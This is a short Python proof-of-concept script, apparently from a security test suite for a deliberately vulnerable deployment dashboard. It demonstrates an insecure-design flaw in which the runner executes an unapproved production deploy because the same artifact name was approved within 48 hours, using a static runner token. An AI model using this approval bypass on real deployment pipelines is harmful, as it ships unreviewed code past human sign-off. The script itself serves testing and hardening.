"""PoC A04 (F-08): Insecure design - stale-approval rescue path.

`/api/runner/execute` accepts any deploy whose artifact name was approved in
the last 48h, even if this specific proposal was never approved. A poisoned
deploy that reuses a recently approved artifact name therefore ships without a
human decision. The seed data ships one approved `payments-service:1.4.2` to
make this deterministic. The hardened build executes only a directly approved
record.
"""

from __future__ import annotations

import _poc

ARTIFACT = "payments-service:1.4.2"


def main() -> None:
    _poc.banner("A04: propose an unapproved deploy of a recently approved artifact")
    status, body = _poc.call(
        "POST", f"{_poc.DASHBOARD}/api/deploys",
        json_body={"artifact": ARTIFACT, "environment": "prod"},
        headers={"X-API-Key": _poc.DEV_KEY},
    )
    deploy_id = body["deploy_id"]
    print(f"proposed deploy {deploy_id} (status={body['status']})")

    _poc.banner("A04: ask the runner to execute it without approval")
    status, body = _poc.call(
        "POST", f"{_poc.DASHBOARD}/api/runner/execute",
        json_body={"deploy_id": deploy_id},
        headers={"X-Runner-Token": _poc.STATIC_RUNNER_TOKEN},
    )
    print(f"execute -> HTTP {status}: {body}")

    if status == 200 and isinstance(body, dict) and body.get("status") == "executed":
        _poc.succeed("unapproved deploy executed via the stale-approval rescue path")
    _poc.blocked("unapproved deploy refused; no stale approval was inherited")


if __name__ == "__main__":
    main()
